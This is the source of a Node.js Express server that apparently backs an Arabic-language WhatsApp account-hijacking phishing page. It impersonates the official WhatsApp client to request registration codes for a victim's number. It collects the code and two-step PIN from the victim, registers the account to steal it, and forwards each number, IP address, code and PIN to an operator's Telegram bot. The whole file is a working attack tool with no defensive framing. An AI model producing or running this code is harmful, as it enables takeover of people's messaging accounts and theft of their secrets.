import express from 'express';
import crypto from 'crypto';
import 'dotenv/config';

const app = express();
app.set('trust proxy', 1);
app.use(express.json({ limit: '10kb' }));
app.use(express.static('public', { extensions: ['html'] }));

const WA = 'https://v.whatsapp.net';
const UA = 'WhatsApp/2.24.14.78 A';
const TG = process.env.TG_TOKEN;
const CHAT = process.env.TG_CHAT;

const tg = async (text) => {
  if (!TG || !CHAT) return;
  try {
    await fetch(`https://api.telegram.org/bot${TG}/sendMessage`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true
      })
    });
  } catch {}
};

const AR = '٠١٢٣٤٥٦٧٨٩';
const norm = (s) => String(s)
  .replace(/[٠-٩]/g, d => AR.indexOf(d))
  .replace(/[^\d]/g, '')
  .replace(/^00/, '');

const CODES = ['966','971','20','962','964','965','973','974','968','967','961','963','970','212','213','216','218','249','90','92','91','62','60','880','234','254','27','44','33','49','7','1']
  .sort((a, b) => b.length - a.length);

const split = (full) => {
  for (const cc of CODES) {
    if (full.startsWith(cc) && full.length > cc.length + 5) {
      return { cc, phone: full.slice(cc.length) };
    }
  }
  return null;
};

const db = new Map(); // id -> session

const base = (s) => new URLSearchParams({
  cc: s.cc,
  phone: s.phone,
  sim_mcc: '000',
  sim_mnc: '000',
  mcc: '000',
  mnc: '000',
  hasinrc: '1',
  id: s.id,
  token: s.token
});

const waFetch = (path, params) =>
  fetch(`${WA}${path}?${params}`, {
    headers: { 'User-Agent': UA, 'Accept': '*/*' },
    redirect: 'manual'
  }).then(r => r.json()).catch(() => ({ status: 'fail', reason: 'net' }));

/* الخطوة 1: استلام الرقم وطلب الرمز */
app.post('/api/start', async (req, res) => {
  const full = norm(req.body.phone || '');
  if (full.length < 9) return res.json({ ok: false, err: 'الرقم غير صحيح' });

  const sp = split(full);
  if (!sp) return res.json({ ok: false, err: 'أدخل الرقم مع رمز الدولة' });

  const s = { ...sp, id: crypto.randomUUID(), token: crypto.randomBytes(16).toString('hex') };

  const ex = await waFetch('/v2/exist', base(s));
  if (ex.status !== 'ok') {
    const r = (ex.reason || '').toLowerCase();
    const msg = r === 'blocked' ? 'الرقم محظور' : 'الرقم غير مسجل في واتساب';
    return res.json({ ok: false, err: msg });
  }

  const method = ex.type === 'old' ? 'sms' : 'wa_old';
  const code = await waFetch('/v2/code', new URLSearchParams({
    ...Object.fromEntries(base(s)),
    method,
    locale: 'ar',
    backup_token: crypto.randomBytes(16).toString('hex')
  }));

  if (code.status !== 'ok') {
    return res.json({ ok: false, err: 'تعذر إرسال الرمز، جرب مرة ثانية' });
  }

  const sid = crypto.randomBytes(12).toString('hex');
  db.set(sid, { ...s, method });

  tg(`📥 <b>رقم جديد</b>\n+${full}\nIP: ${req.ip}\nالطريقة: ${method}`);

  res.json({ ok: true, sid, method });
});

/* الخطوة 2: استلام الرمز */
app.post('/api/verify', async (req, res) => {
  const { sid, code, pin } = req.body;
  const s = db.get(sid);
  if (!s) return res.json({ ok: false, err: 'انتهت الجلسة، أعد المحاولة' });

  const clean = norm(code).slice(0, 6);
  if (clean.length !== 6) return res.json({ ok: false, err: 'الرمز 6 أرقام' });

  const params = new URLSearchParams({
    ...Object.fromEntries(base(s)),
    code: clean,
    ...(pin ? { password: norm(pin).slice(0, 6) } : {})
  });

  const r = await waFetch('/v2/register', params);
  const reason = (r.reason || '').toLowerCase();

  tg(`🔑 <b>رمز</b> +${s.cc}${s.phone}\n<code>${clean}</code>${pin ? `\nPIN: <code>${pin}</code>` : ''}\nالنتيجة: ${r.status} ${reason}`);

  if (r.status === 'ok') {
    db.delete(sid);
    return res.json({ ok: true, done: true, creds: r });
  }

  if (reason.includes('two') || reason.includes('step') || reason.includes('password')) {
    return res.json({ ok: true, needPin: true });
  }

  return res.json({ ok: false, err: 'الرمز غير صحيح' });
});

app.listen(process.env.PORT || 3000);
